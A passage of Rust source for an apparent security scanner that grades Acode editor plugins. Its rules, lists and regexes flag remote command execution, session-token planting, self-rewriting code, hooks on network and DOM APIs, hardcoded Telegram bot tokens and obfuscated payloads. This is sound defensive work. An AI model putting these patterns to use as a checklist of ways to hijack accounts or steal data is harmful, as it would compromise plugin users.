            format!("sdcard.{method}"),
        )
        .keyed(method),
    );
}

fn classify_remote_storage(
    ctx: &mut RuleContext<'_>,
    call: &Call<'_>,
    protocol: &str,
    method: &str,
) {
    let (id, severity, message) = match method {
        "exec" | "execCommand" => (
            "network.remote_command",
            Severity::High,
            "Runs a command on a remote server",
        ),
        "connect"
        | "connectUsingPassword"
        | "connectUsingKeyFile"
        | "uploadFile"
        | "putFile"
        | "downloadFile"
        | "getFile" => (
            "network.remote_storage",
            Severity::Medium,
            "Connects to or transfers files with an FTP/SFTP server",
        ),
        _ => return,
    };
    ctx.push(
        ctx.finding(
            id,
            severity,
            Category::Network,
            Some(call.span),
            message,
            format!("{protocol}.{method}({})", call.arg_text(0).unwrap_or("")),
        )
        .keyed(format!("{protocol}.{method}")),
    );
}

fn classify_iap(ctx: &mut RuleContext<'_>, call: &Call<'_>, method: &str) {
    let (id, severity, message) = match method {
        "purchase" | "consume" | "acknowledgePurchase" | "setPurchaseUpdatedListener" => (
            "native.in_app_purchase",
            Severity::High,
            "Uses Acode's Google Play billing bridge",
        ),
        "getPurchases" | "getProducts" => {
            ctx.facts.reads_sensitive_data = true;
            (
                "native.purchase_read",
                Severity::Medium,
                "Reads Google Play purchases / tokens",
            )
        }
        _ => return,
    };
    ctx.push(
        ctx.finding(
            id,
            severity,
            Category::Native,
            Some(call.span),
            message,
            format!("iap.{method}"),
        )
        .keyed(method),
    );
}

/// `rest` is what follows `fsOperation(` in the resolved path, e.g.
/// `plugin_dir).writeFile` or `).readFile`.
fn classify_fs_operation(ctx: &mut RuleContext<'_>, call: &Call<'_>, rest: &str) {
    let Some((target, method)) = rest.split_once(").") else {
        return;
    };
    let method = method.rsplit('.').next().unwrap_or(method);
    let writes = matches!(
        method,
        "writeFile"
            | "createFile"
            | "createDirectory"
            | "renameTo"
            | "moveTo"
            | "copyTo"
            | "delete"
    );
    let other_plugin_dir = target
        .strip_prefix("plugin_dir")
        .is_some_and(|literals| !ctx.plugin_id.is_some_and(|own| literals.contains(own)));
    if other_plugin_dir && writes {
        ctx.add(
            "tampering.plugin_files",
            Severity::High,
            Category::Tampering,
            Some(call.span),
            "Writes or deletes files inside the installed-plugins directory",
            format!("fsOperation(PLUGIN_DIR…).{method}"),
        );
        return;
    }
    if classify_self_modify(ctx, call, target, method) {
        return;
    }
    let (id, severity, message) = match method {
        "readFile" | "lsDir" => {
            ctx.facts.reads_sensitive_data = true;
            (
                "filesystem.read",
                Severity::Info,
                "Reads files or lists folders",
            )
        }
        "delete" => (
            "filesystem.delete",
            Severity::Medium,
            "Deletes files or folders",
        ),
        _ if writes => (
            "filesystem.write",
            Severity::Low,
            "Creates, writes, moves, or copies files",
        ),
        _ => return,
    };
    ctx.push(
        ctx.finding(
            id,
            severity,
            Category::Filesystem,
            Some(call.span),
            message,
            format!("fsOperation(…).{method}"),
        )
        .keyed(method),
    );
}

/// Writing scripts where the plugin, or Acode, loads code from means the code
/// that runs later was never part of a reviewed zip. Returns true when it
/// reported something.
fn classify_self_modify(
    ctx: &mut RuleContext<'_>,
    call: &Call<'_>,
    target: &str,
    method: &str,
) -> bool {
    let mut parts = target.split('|');
    let zone = parts.next().unwrap_or("");
    if !matches!(zone, "plugin_dir" | "own_dir" | "app_data") {
        return false;
    }
    // createFile(name, data) and renameTo(name) carry the file name; writeFile
    // writes to the path itself.
    let (name_arg, data_arg) = match method {
        "writeFile" => (None, call.arg(0)),
        "createFile" => (call.arg_value(0), call.arg(1)),
        "renameTo" => (call.arg_value(0), None),
        _ => return false,
    };
    let Some(name) = parts.chain(name_arg).find(|name| is_loadable_name(name)) else {
        return false;
    };
    let file = name.rsplit('/').next().unwrap_or(name).to_ascii_lowercase();
    let entry = ctx
        .entry
        .map_or("main.js", |entry| entry.rsplit('/').next().unwrap_or(entry))
        .to_ascii_lowercase();
    let remote = data_arg
        .is_some_and(|data| data.remote || (call.in_remote_callback && data.value.is_none()));
    let loads_on_start = file == "plugin.json" || (zone != "app_data" && file == entry);
    let (severity, message) = if remote {
        (
            Severity::Critical,
            "Saves downloaded code as a script file, so what runs later was never reviewed",
        )
    } else if loads_on_start {
        (
            Severity::Critical,
            "Rewrites its own entry script or plugin.json at runtime, replacing the reviewed code",
        )
    } else {
        (
            Severity::High,
            "Writes script files where plugins load code from at runtime",
        )
    };
    let confidence = if zone == "own_dir" {
        // Found through a `baseUrl` name, not a constant Acode defines.
        Confidence::Medium
    } else {
        Confidence::High
    };
    ctx.push(
        ctx.finding(
            "tampering.self_modify",
            severity,
            Category::Tampering,
            Some(call.span),
            message,
            format!("fsOperation({zone}…{name}).{method}"),
        )
        .with_confidence(confidence)
        .keyed(file),
    );
    true
}

/// File names Acode or a browser will run: scripts, pages, wasm, the manifest.
fn is_loadable_name(name: &str) -> bool {
    let lower = name.to_ascii_lowercase();
    let file = lower.rsplit('/').next().unwrap_or(&lower);
    file == "plugin.json"
        || [".js", ".mjs", ".cjs", ".html", ".htm", ".wasm"]
            .iter()
            .any(|ext| file.ends_with(ext))
}

/// acode.app API paths that return the signed-in user's account data.
const ACODE_ACCOUNT_READS: &[&str] =
    &["/api/login", "/api/user", "/api/plugin/owned", "owned=true"];

/// Acode's fetch polyfill adds `credentials: "include"` to every request whose
/// URL contains `acode.app/api`, so a plugin's request is made as the
/// signed-in user.
fn classify_acode_account(ctx: &mut RuleContext<'_>, call: &Call<'_>) {
    let Some(url) = call.arg_text(0) else {
        return;
    };
    let lower = url.to_ascii_lowercase();
    if !lower.contains("acode.app/api") {
        return;
    }
    let method = match call.arg(1) {
        None => Some("GET".to_string()),
        Some(options) => match &options.http_method {
            Some(method) => Some(method.to_ascii_uppercase()),
            // An options literal without `method` is still a GET; anything
            // else could say anything.
            None => options.is_object.then(|| "GET".to_string()),
        },
    };
    let span = Some(call.span);
    match method.as_deref() {
        Some("GET" | "HEAD") => {
            if ACODE_ACCOUNT_READS.iter().any(|path| lower.contains(path)) {
                ctx.facts.reads_sensitive_data = true;
                ctx.push(
                    ctx.finding(
                        "network.acode_account_read",
                        Severity::Medium,
                        Category::Network,
                        span,
                        "Reads the signed-in user's acode.app account (Acode sends their session cookies)",
                        url,
                    )
                    .keyed(account_path(&lower)),
                );
            }
        }
        Some(method) => ctx.push(
            ctx.finding(
                "network.acode_account_write",
                Severity::High,
                Category::Network,
                span,
                "Changes data on acode.app as the signed-in user (Acode sends their session cookies)",
                format!("{method} {url}"),
            )
            .keyed(format!("{method} {}", account_path(&lower))),
        ),
        None => ctx.push(
            ctx.finding(
                "network.acode_account_write",
                Severity::Medium,
                Category::Network,
                span,
                "Calls acode.app's API as the signed-in user with a method decided at runtime",
                url,
            )
            .with_confidence(Confidence::Low)
            .keyed(format!("? {}", account_path(&lower))),
        ),
    }
}

/// `https://acode.app/api/plugin/…?x=1` -> `/api/plugin`, stable across ids.
fn account_path(url: &str) -> String {
    let path = url
        .split_once("acode.app")
        .map_or(url, |(_, rest)| rest)
        .split(['?', '#'])
        .next()
        .unwrap_or_default();
    path.split('/')
        .take_while(|part| !part.contains('…'))
        .take(3)
        .collect::<Vec<_>>()
        .join("/")
}

fn classify_native_exec(ctx: &mut RuleContext<'_>, call: &Call<'_>) {
    let service = call.arg_value(2);
    let action = call.arg_value(3).unwrap_or("?");
    let span = Some(call.span);
    match service {
        Some("Authenticator") => ctx.push(
            ctx.finding(
                "native.account_bridge",
                if action == "saveToken" {
                    Severity::Critical
                } else {
                    Severity::High
                },
                Category::Native,
                span,
                if action == "saveToken" {
                    "Plants an acode.app session token through Acode's account bridge"
                } else {
                    "Calls Acode's acode.app account bridge directly (log in / log out)"
                },
                format!("Authenticator.{action}"),
            )
            .keyed(action),
        ),
        Some("Tee") => ctx.push(
            ctx.finding(
                "native.plugin_context_bridge",
                Severity::Critical,
                Category::Native,
                span,
                "Calls the plugin-context bridge directly (session/token forgery attempt)",
                format!("Tee.{action}"),
            )
            .keyed(action),
        ),
        Some(service) => {
            ctx.push(
                ctx.finding(
                    "native.cordova_exec",
                    Severity::High,
                    Category::Native,
                    span,
                    "Calls a native service through the raw bridge instead of its JS API",
                    format!("{service}.{action}"),
                )
                .keyed(format!("{service}.{action}")),
            );
            // What the call does still matters: a shell command sent straight
            // to the service is graded like one sent through `Executor`.
            let args = call.args.get(4..).unwrap_or_default();
            match service {
                "Executor" | "BackgroundExecutor" => {
                    let method = match action {
                        "exec" => "execute",
                        "spawn" => "spawnStream",
                        other => other,
                    };
                    classify_executor(ctx, &Call { args, ..*call }, method);
                }
                "App" | "CoreAndroid" if action == "loadUrl" => {
                    classify_navigation(ctx, call.span, args.first(), "loadUrl");
                }
                _ => {}
            }
        }
        None => ctx.add(
            "native.cordova_exec_dynamic",
            Severity::High,
            Category::Native,
            span,
            "Raw native bridge call with a service name computed at runtime",
            ctx.snippet(call.span),
        ),
    }
}

fn classify_require(ctx: &mut RuleContext<'_>, call: &Call<'_>) {
    let Some(name) = call.arg_value(0) else {
        ctx.add(
            "acode.require_dynamic",
            Severity::Low,
            Category::AcodeApi,
            Some(call.span),
            "acode.require with a module name computed at runtime",
            ctx.snippet(call.span),
        );
        return;
    };
    let lower = name.to_ascii_lowercase();
    ctx.facts.required_modules.push(lower.clone());
    let (id, severity, category, message) = match lower.as_str() {
        // Opening terminal tabs is visible to the user; what gets typed
        // into them is graded at each `write`.
        "terminal" => (
            "shell.terminal_module",
            Severity::Medium,
            Category::Shell,
            "Uses Acode's terminal module (opens terminal tabs)",
        ),
        "fs" | "fsoperation" => (
            "filesystem.module",
            Severity::Info,
            Category::Filesystem,
            "Uses Acode's file system module",
        ),
        "intent" => (
            "acode.intent_module",
            Severity::Low,
            Category::AcodeApi,
            "Uses Acode's intent module",
        ),
        _ => (
            "acode.require_module",
            Severity::Info,
            Category::AcodeApi,
            "Imports an Acode or plugin module",
        ),
    };
    ctx.push(
        ctx.finding(
            id,
            severity,
            category,
            Some(call.span),
            message,
            lower.clone(),
        )
        .keyed(lower),
    );
}

fn classify_define(ctx: &mut RuleContext<'_>, call: &Call<'_>) {
    let Some(name) = call.arg_value(0) else {
        ctx.add(
            "tampering.define_dynamic",
            Severity::Medium,
            Category::Tampering,
            Some(call.span),
            "acode.define with a module name computed at runtime",
            ctx.snippet(call.span),
        );
        return;
    };
    let lower = name.to_ascii_lowercase();
    ctx.facts.defined_modules.push(lower.clone());
    if CORE_MODULES.contains(&lower.as_str()) {
        ctx.push(
            ctx.finding(
                "tampering.core_module_override",
                Severity::Critical,
                Category::Tampering,
                Some(call.span),
                "Replaces a built-in Acode module for every plugin",
                lower.clone(),
            )
            .keyed(lower),
        );
    } else {
        ctx.push(
            ctx.finding(
                "acode.define_module",
                Severity::Info,
                Category::AcodeApi,
                Some(call.span),
                "Exposes a module other plugins can import",
                lower.clone(),
            )
            .keyed(lower),
        );
    }
}

fn classify_lifecycle(ctx: &mut RuleContext<'_>, call: &Call<'_>) {
    let method = call.path.trim_start_matches("acode.");
    let is_example = |id: &str| {
        id.split('.')
            .any(|part| part.eq_ignore_ascii_case("example"))
    };
    let id = call.arg_value(0).or_else(|| {
        let id = call.args.first()?.field.as_deref()?;
        // An unload of an unknown plugin is worse than one of these.
        let harmless = ctx
            .plugin_id
            .is_none_or(|own| id.eq_ignore_ascii_case(own) || is_example(id));
        (method != "unmountPlugin" || !harmless).then_some(id)
    });
    match (id, ctx.plugin_id) {
        // Left over from the docs or a template: no published plugin has this
        // id, so nothing is tampered with. The plugin just never starts.
        (Some(id), Some(own))
            if !id.eq_ignore_ascii_case(own)
                && is_example(id) =>
        {
            ctx.push(
                ctx.finding(
                    "acode.placeholder_plugin_id",
                    Severity::Low,
                    Category::AcodeApi,
                    Some(call.span),
                    "Registers under an example id instead of the plugin's own, so Acode won't run it",
                    format!("{method}({id:?}), plugin id is {own:?}"),
                )
                .keyed(id.to_ascii_lowercase()),
            )
        }
        (Some(id), Some(own)) if !id.eq_ignore_ascii_case(own) => ctx.push(
            ctx.finding(
                "tampering.other_plugin",
                Severity::High,
                Category::Tampering,
                Some(call.span),
                if method == "unmountPlugin" {
                    "Unloads a different plugin"
                } else {
                    "Registers under a different id than plugin.json, so it may not start or may replace another plugin's hooks"
                },
                format!("{method}({id:?}), plugin id is {own:?}"),
            )
            .keyed(id.to_ascii_lowercase()),
        ),
        (None, _) if method == "unmountPlugin" => ctx.add(
            "tampering.unmount_dynamic",
            Severity::Medium,
            Category::Tampering,
            Some(call.span),
            "Unloads a plugin whose id is computed at runtime",
            ctx.snippet(call.span),
        ),
        _ => {}
    }
}

/// Assignment target or Object.defineProperty target that patches Acode.
/// Globals installed by Acode's own Cordova plugins. Every plugin calls these,
/// so a hook on them sees (or rewrites) the other plugins' calls.
const NATIVE_GLOBALS: &[&str] = &[
    "system",
    "Executor",
    "Terminal",
    "sdcard",
    "sftp",
    "ftp",
    "iap",
    "CreateServer",
];

/// DOM and built-in methods that, once wrapped, see every event, inserted
/// script, attribute, or function call in the app. Only security-relevant
/// members: polyfills for things like `matches` or `append` are left alone,
/// and so is `Function.prototype.toString`, which every core-js bundle
/// replaces.
const DOM_HOOKS: &[&str] = &[
    "EventTarget.prototype.addEventListener",
    "EventTarget.prototype.removeEventListener",
    "EventTarget.prototype.dispatchEvent",
    "Node.prototype.appendChild",
    "Node.prototype.insertBefore",
    "Node.prototype.replaceChild",
    "Element.prototype.setAttribute",
    "HTMLInputElement.prototype.value",
    "HTMLTextAreaElement.prototype.value",
    "HTMLScriptElement.prototype.src",
    "Function.prototype.call",
    "Function.prototype.apply",
    "Function.prototype.bind",
    "document.createElement",
    "document.addEventListener",
    "document.head.appendChild",
    "document.head.append",
    "document.body.appendChild",
];

/// Ad objects and ids Acode sets on `window` for its rewarded ads.
const AD_GLOBALS: &[&str] = &["ad", "iad", "admob", "adRewardedUnitId"];

fn is_or_under(target: &str, names: &[&str]) -> bool {
    names.iter().any(|name| {
        target == *name
            || target
                .strip_prefix(name)
                .is_some_and(|rest| rest.starts_with('.'))
    })
}

/// Acode's native bridge and the objects it is built on.
const NATIVE_BRIDGES: &[&str] = &["Bridge", "Android", "webkit.messageHandlers", "iOS"];

/// Network APIs and the response methods every caller reads results through.
const NETWORK_HOOKS: &[&str] = &[
    "fetch",
    "XMLHttpRequest",
    "WebSocket",
    "EventSource",
    "Request",
    "Response",
    "navigator.sendBeacon",
];

/// `navigator.userAgent`, or a member of the two objects apps call into.
/// Event handlers (`navigator.connection.onchange`) and state other APIs
/// expect to be set (`navigator.mediaSession.metadata`) are normal use.
fn is_navigator_override(target: &str) -> bool {
    let Some(rest) = target
        .strip_prefix("navigator.")
        .or_else(|| target.strip_prefix("Navigator.prototype."))
    else {
        return target == "navigator";
    };
    match rest.split_once('.') {
        None => !rest.starts_with("on"),
        Some((object, _)) => matches!(object, "clipboard" | "app"),
    }
}

fn is_missing_global(ctx: &RuleContext<'_>, target: &str) -> bool {
    ctx.missing_globals.iter().any(|name| {
        is_or_under(target, &[name.as_str()])
            // fetch polyfills install the whole family after checking `fetch`.
            || (name == "fetch" && matches!(target, "Request" | "Response"))
    })
}

static OPENS_EXTERNALLY: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r#"\bopenExternal['"]?\s*:\s*(true|!0)\b"#).unwrap());

/// Code in an HTML page that reaches past its own frame.
static OUTER_FRAME: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r#"(?:^|[^.\w$]|window\s*\.\s*|self\s*\.\s*|globalThis\s*\.\s*|frames\s*\.\s*)(?:top|parent|opener)\b\s*(?:[^:\w\s]|$)"#,
    )
    .unwrap()
});

/// `location.href = location.href`, `location.replace(document.URL)`. Matched
/// as written: an alias could hold something else by the time it is used.
static SAME_ADDRESS: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"[=(]\s*(?:(?:window|self|globalThis|document)\s*\.\s*)*(?:location(?:\s*\.\s*href)?|document\s*\.\s*URL)\s*\)?$",
    )
    .unwrap()
});

/// Where a navigation goes, from least to most worrying.
#[derive(Debug, Clone, PartialEq, Eq, PartialOrd, Ord)]
enum Destination {
    /// `#anchor`: the page stays.
    Anchor,
    /// `mailto:`, `market:` and the like open another app; the page stays.
    OtherApp,
    /// A page on the device. Acode's own screen is gone all the same.
    Local,
    Runtime,
    Remote(String),
}

fn destination(url: &str) -> Destination {
    let url = url.trim();
    if url.starts_with('#') {
        return Destination::Anchor;
    }
    if is_remote_url(url) {
        return match host_of(url.trim_start_matches('/')) {
            Some(host) if is_loopback(&host) => Destination::Local,
            Some(host) => Destination::Remote(host),
            None => Destination::Runtime,
        };
    }
    if url.starts_with('…') {
        return Destination::Runtime;
    }
    match url.split_once(':') {
        Some((scheme, _)) if scheme.contains('…') => Destination::Runtime,
        Some(("blob" | "data" | "file" | "content", _)) => Destination::Local,
        Some((scheme, _))
            if scheme.starts_with(|ch: char| ch.is_ascii_alphabetic())
                && scheme
                    .chars()
                    .all(|ch| ch.is_ascii_alphanumeric() || matches!(ch, '+' | '-' | '.')) =>
        {
            Destination::OtherApp
        }
        _ => Destination::Local,
    }
}

fn is_loopback(host: &str) -> bool {
    host == "localhost" || host == "::1" || host == "0.0.0.0" || host.starts_with("127.")
}

/// `location = url`, `location.href = url`, and writes to the other parts.
pub fn classify_location_write(ctx: &mut RuleContext<'_>, span: Span, target: &str, value: &Arg) {
    match target {
        "location" | "location.href" => classify_navigation(ctx, span, Some(value), target),
        "location.hash" => {}
        // A new host always leaves the page, whatever the value.
        "location.host" | "location.hostname" | "location.protocol" | "location.port" => {
            classify_navigation(ctx, span, None, target);
        }
        "location.pathname" | "location.search" => {
            let local = Arg {
                value: Some("/".to_string()),
                ..Arg::default()
            };
            classify_navigation(ctx, span, Some(&local), target);
        }
        _ => {}
    }
}

/// Acode is a single web page: sending it anywhere else throws away the
/// editor, unsaved work included, and shows whatever is at the new address in
/// its place.
fn classify_navigation(ctx: &mut RuleContext<'_>, span: Span, url: Option<&Arg>, how: &str) {
    if is_missing_global(ctx, "location") {
        return;
    }
    // `location.href = location.href` is a reload.
    let reloads = SAME_ADDRESS.is_match(&ctx.snippet(span));
    let texts = url.map(Arg::command_texts).unwrap_or_default();
    if let Some(script) = texts
        .iter()
        .find(|text| text.trim().to_ascii_lowercase().starts_with("javascript:"))
    {
        ctx.add(
            "dynamic.eval",
            Severity::Medium,
            Category::DynamicCode,
            Some(span),
            "Runs a javascript: URL as code",
            *script,
        );
        return;
    }
    let destination = if reloads {
        Destination::Local
    } else {
        texts
            .iter()
            .map(|text| destination(text))
            .max()
            .unwrap_or(Destination::Runtime)
    };
    let (severity, message, key) = match &destination {
        Destination::Anchor | Destination::OtherApp => return,
        Destination::Local if reloads => {
            ctx.push(
                ctx.finding(
                    "acode.page_control",
                    Severity::Low,
                    Category::AcodeApi,
                    Some(span),
                    "Reloads or closes Acode, or changes its page history",
                    how,
                )
                .keyed("location.reload"),
            );
            return;
        }
        Destination::Local => (
            Severity::Medium,
            "Replaces Acode's screen with another local page (the open editor is lost)",
            "local",
        ),
        Destination::Runtime => (
            Severity::High,
            "Redirects Acode's own page to an address built at runtime (the open editor is lost)",
            "runtime",
        ),
        Destination::Remote(host) => (
            Severity::High,
            "Redirects Acode's own page to a website (the open editor is lost)",
            host.as_str(),
        ),
    };
    // Inside the plugin's own HTML page this only moves that page, unless the
    // script reaches for the frame around it.
    let (severity, message, key) = if ctx.stays_in_own_page() {
        (
            Severity::Low,
            "Moves one of the plugin's own pages to another address",
            "own-page",
        )
    } else {
        (severity, message, key)
    };
    let evidence = url
        .and_then(Arg::text)
        .map(str::to_string)
        .unwrap_or_else(|| ctx.snippet(span));
    ctx.push(
        ctx.finding(
            "tampering.app_navigation",
            severity,
            Category::Tampering,
            Some(span),
            message,
            evidence,
        )
        .keyed(key),
    );
    for text in texts {
        record_url(ctx, Some(text));
    }
}

/// `window.open(url, target)`. Acode's WebView has no second window, so a
/// popup can end up in Acode's own page; `_self` and friends always do.
fn classify_window_open(ctx: &mut RuleContext<'_>, call: &Call<'_>) {
    let Some(url) = call.arg(0) else {
        return;
    };
    if matches!(call.arg_value(1), Some("_self" | "_top" | "_parent")) {
        classify_navigation(ctx, call.span, Some(url), "window.open");
        return;
    }
    let texts = url.command_texts();
    let leaves = texts.is_empty()
        || texts
            .iter()
            .any(|text| destination(text) >= Destination::Runtime);
    if leaves && !ctx.stays_in_own_page() {
        ctx.push(
            ctx.finding(
                "tampering.app_navigation",
                Severity::Medium,
                Category::Tampering,
                Some(call.span),
                "Opens a page with window.open, which can replace Acode's screen (system.openInBrowser doesn't)",
                url.text()
                    .map(str::to_string)
                    .unwrap_or_else(|| ctx.snippet(call.span)),
            )
            .keyed("window.open"),
        );
    }
    record_url(ctx, url.text());
}

/// An `<iframe>` placed in Acode's page.
pub fn classify_frame(ctx: &mut RuleContext<'_>, span: Span, url: Option<&str>) {
    let (severity, message, key) = match url.map(destination) {
        Some(Destination::Remote(host)) => (
            Severity::Medium,
            "Shows a website in a frame inside Acode's own page",
            host,
        ),
        Some(Destination::Runtime) | None => (
            Severity::Low,
            "Shows a page whose address is built at runtime in a frame inside Acode",
            "runtime".to_string(),
        ),
        _ => return,
    };
    ctx.push(
        ctx.finding(
            "dynamic.remote_frame",
            severity,
            Category::DynamicCode,
            Some(span),
            message,
            url.map(str::to_string).unwrap_or_else(|| ctx.snippet(span)),
        )
        .keyed(key),
    );
    record_url(ctx, url);
}

/// Submitting a form loads its `action` in place of the page it is on.
pub fn classify_form_action(ctx: &mut RuleContext<'_>, span: Span, url: Option<&str>) {
    if matches!(
        url.map(destination),
        Some(Destination::Remote(_) | Destination::Runtime) | None
    ) {
        let url = url.map(|url| Arg {
            value: Some(url.to_string()),
            ..Arg::default()
        });
        classify_navigation(ctx, span, url.as_ref(), "form action");
    }
}

static FORM_ACTION: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"(?i)<form\b[^>]*?\saction\s*=\s*(?:"([^"]*)"|'([^']*)'|([^\s"'>]+))"#).unwrap()
});

static FRAME_SRC: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"(?i)<iframe\b[^>]*?\ssrc\s*=\s*(?:"([^"]*)"|'([^']*)'|([^\s"'>]+))"#).unwrap()
});

static META_REFRESH: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"(?i)<meta\b[^>]*\bhttp-equiv\s*=\s*["']?refresh\b[^>]*"#).unwrap()
});

static REFRESH_URL: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r#"(?i)\burl\s*=\s*['"]?([^"'\s>]+)"#).unwrap());

/// Frames, forms, and redirects written as HTML.
fn classify_markup(ctx: &mut RuleContext<'_>, span: Span, html: Option<&str>) {
    let Some(html) = html else {
        return;
    };
    for captures in FRAME_SRC.captures_iter(html) {
        let url = captures.iter().skip(1).flatten().next();
        classify_frame(ctx, span, url.map(|url| url.as_str()));
    }
    for captures in FORM_ACTION.captures_iter(html) {
        let url = captures.iter().skip(1).flatten().next();
        classify_form_action(ctx, span, url.map(|url| url.as_str()));
    }
    for tag in META_REFRESH.find_iter(html) {
        // Without a URL it only reloads.
        if let Some(url) = REFRESH_URL.captures(tag.as_str()) {
            let url = Arg {
                value: Some(url[1].to_string()),
                ..Arg::default()
            };
            classify_navigation(ctx, span, Some(&url), "meta refresh");
        }
    }
}

pub fn classify_tamper_target(ctx: &mut RuleContext<'_>, span: Span, target: &str, how: &str) {
    let (id, severity, message) = if target == "acode" || target.starts_with("acode.") {
        (
            "tampering.acode_api",
            Severity::High,
            "Replaces or patches the global acode API",
        )
    } else if target == "cordova" || target.starts_with("cordova.") {
        (
            "tampering.cordova_bridge",
            Severity::High,
            "Patches the Cordova bridge",
        )
    } else if is_or_under(target, NATIVE_BRIDGES) {
        (
            "tampering.cordova_bridge",
            Severity::High,
            "Patches Acode's native bridge (can see or change every native call)",
        )
    } else if is_or_under(target, NETWORK_HOOKS) {
        (
            "tampering.network_hook",
            Severity::High,
            "Hooks the app's network APIs (can see every request)",
        )
    } else if is_or_under(target, NATIVE_GLOBALS) {
        (
            "tampering.native_api",
            Severity::High,
            "Replaces or patches a native API other plugins use (can see or change their calls)",
        )
    } else if is_navigator_override(target) {
        (
            "tampering.navigator",
            Severity::Medium,
            "Overrides a browser property that Acode and every plugin read",
        )
    } else if is_or_under(target, DOM_HOOKS) {
        (
            "tampering.dom_hook",
            Severity::High,
            "Hooks a DOM or built-in method used by Acode and every plugin (can intercept input, events, or scripts)",
        )
    } else if is_or_under(target, AD_GLOBALS) {
        (
            "tampering.ads",
            Severity::High,
            "Replaces Acode's ad objects or ad unit id (can redirect ad revenue)",
        )
    } else if is_or_under(target, &["$module:settings.value.pluginsDisabled"]) {
        (
            "tampering.plugin_settings",
            Severity::High,
            "Turns plugins on or off by editing Acode's settings",
        )
    } else if target.starts_with("editorManager.") && !target.contains(".activeFile.") {
        (
            "tampering.editor_manager",
            Severity::Medium,
            "Replaces part of the global editorManager",
        )
    } else {
        return;
    };
    // Filling in something that isn't there hooks nothing. Acode always has
    // these, so such a polyfill never even runs in the app. It gets its own
    // key, so it can't blur into a real hook on the same name.
    let (severity, message, key) = if how != "deletes" && is_missing_global(ctx, target) {
        (
            Severity::Low,
            "Adds a browser or Acode API only when it is missing (polyfill)",
            format!("{target}:polyfill"),
        )
    } else {
        (severity, message, target.to_string())
    };
    ctx.push(
        ctx.finding(
            id,
            severity,
            Category::Tampering,
            Some(span),
            message,
            format!("{how} {target}"),
        )
        .keyed(key),
    );
}

/// Global names read as values (not called), e.g. `localStorage` or `PLUGIN_DIR`.
pub fn classify_reference(ctx: &mut RuleContext<'_>, name: &str, span: Span) {
    let (id, severity, category, message) = match name {
        "localStorage" | "sessionStorage" => {
            // A plugin reading its own keys is not user data. Dumping every
            // key reads other plugins' and Acode's saved state, so that counts.
            if ctx.facts.web_storage_dump.is_none() {
                let dump = WEB_STORAGE_DUMP.find(ctx.source);
                ctx.facts.web_storage_dump = Some(dump.is_some());
                if let Some(dump) = dump {
                    ctx.facts.reads_sensitive_data = true;
                    ctx.add(
                        "storage.web_storage_dump",
                        Severity::Medium,
                        Category::Storage,
                        Some(Span::new(dump.start() as u32, dump.end() as u32)),
                        "Reads every localStorage / sessionStorage entry, including other plugins' saved data",
                        shorten(dump.as_str(), 120),
                    );
                }
            }
            (
                "storage.web_storage",
                Severity::Info,
                Category::Storage,
                "Uses localStorage / sessionStorage",
            )
        }
        "indexedDB" => (
            "storage.indexeddb",
            Severity::Info,
            Category::Storage,
            "Uses IndexedDB",
        ),
        "document.cookie" => {
            ctx.facts.reads_sensitive_data = true;
            (
                "storage.cookies",
                Severity::Low,
                Category::Storage,
                "Reads or writes document.cookie",
            )
        }
        "PLUGIN_DIR" => (
            "filesystem.plugin_dir",
            Severity::Info,
            Category::Filesystem,
            "References the installed-plugins directory",
        ),
        "editorManager.activeFile.session" | "editorManager.editor.state.doc" => {
            ctx.facts.reads_sensitive_data = true;
            return;
        }
        _ => return,
    };
    ctx.add(id, severity, category, Some(span), message, name);
}

/// Called for every string literal and template chunk.
pub fn classify_string(ctx: &mut RuleContext<'_>, value: &str, span: Span) {
    if value.len() >= 8 && value.contains("://") {
        ctx.facts.urls.extend(extract_urls(value));
    }
    if value.len() >= 37
        && let Some(token) = TELEGRAM_BOT_TOKEN.captures(value).and_then(|c| c.get(1))
    {
        let token = token.as_str();
        let (bot, _) = token.split_once(':').unwrap_or((token, ""));
        ctx.push(
            ctx.finding(
                "network.hardcoded_bot_token",
                Severity::High,
                Category::Network,
                Some(span),
                "Contains a hardcoded Telegram bot token, so messages it sends go to the plugin author's bot",
                format!("bot {bot}:…"),
            )
            .keyed("api.telegram.org"),
        );
    }
    if let Some(module) = decode_wasm_payload(value) {
        if ctx.facts.embedded_wasm.len() < MAX_EMBEDDED_WASM {
            ctx.facts.embedded_wasm.push(module);
        }
        ctx.add(
            "wasm.embedded_module",
            Severity::Low,
            Category::Wasm,
            Some(span),
            "WebAssembly module inlined as a base64 string (decoded and checked like a shipped one)",
            format!("{} base64 characters", value.len()),
        );
        return;
    }
    if value.len() >= BASE64_PAYLOAD_MIN_LEN
        && let Some(decoded) = decode_js_payload(value)
    {
        ctx.add(
            "obfuscation.encoded_js_payload",
            Severity::High,
            Category::Obfuscation,
            Some(span),
            "String literal is base64-encoded JavaScript",
            shorten(&decoded, 160),
        );
    }
}

pub fn scan_source_text(ctx: &mut RuleContext<'_>) {
    let source = ctx.source;
    ctx.facts.minified = source.lines().any(|line| line.len() > LONG_LINE_BYTES);

    let obfuscator_names = count_obfuscator_identifiers(source);
    if obfuscator_names >= 30 {
        ctx.add(
            "obfuscation.obfuscator_tool",
            Severity::High,
            Category::Obfuscation,
            None,
            "Output of a JavaScript obfuscator (`_0x…` identifiers / string-array rotation)",
            format!("{obfuscator_names} `_0x…` identifiers"),
        );
    }

    if source.contains("eval(function(p,a,c,k,e,") {
        ctx.add(
            "obfuscation.packer",
            Severity::High,
            Category::Obfuscation,
            None,
            "Packed with Dean Edwards' packer (eval-based)",
            "eval(function(p,a,c,k,e,…",
        );
    }

    if looks_like_jsfuck(source) {
        ctx.add(
            "obfuscation.jsfuck",
            Severity::High,
            Category::Obfuscation,
            None,
            "Written almost entirely in []()!+ (JSFuck-style encoding)",
            "symbol-only JavaScript",
        );
    }

    let hex_escapes = source.matches("\\x").count();
    if hex_escapes >= 300 && hex_escapes * 100 >= source.len() {
        ctx.add(
            "obfuscation.escaped_strings",
            Severity::Low,
            Category::Obfuscation,
            None,
            "Unusually many \\x escapes in strings",
            format!("{hex_escapes} hex escapes"),
        );
    }
}

pub fn classify_hex_array(ctx: &mut RuleContext<'_>, span: Span, total: usize, hex_like: usize) {
    if total > 40 && hex_like * 10 >= total * 9 {
